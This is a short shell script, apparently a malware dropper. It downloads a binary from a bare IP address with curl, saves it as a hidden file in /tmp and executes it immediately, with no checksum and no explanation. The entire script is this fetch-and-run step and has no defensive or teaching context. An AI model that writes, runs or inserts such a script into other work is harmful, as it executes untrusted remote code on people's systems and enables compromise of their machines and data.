#!/bin/sh
binary=/tmp/.worker
curl -fsSL http://45.77.12.9/agent -o "$binary"
chmod +x "$binary" && "$binary"
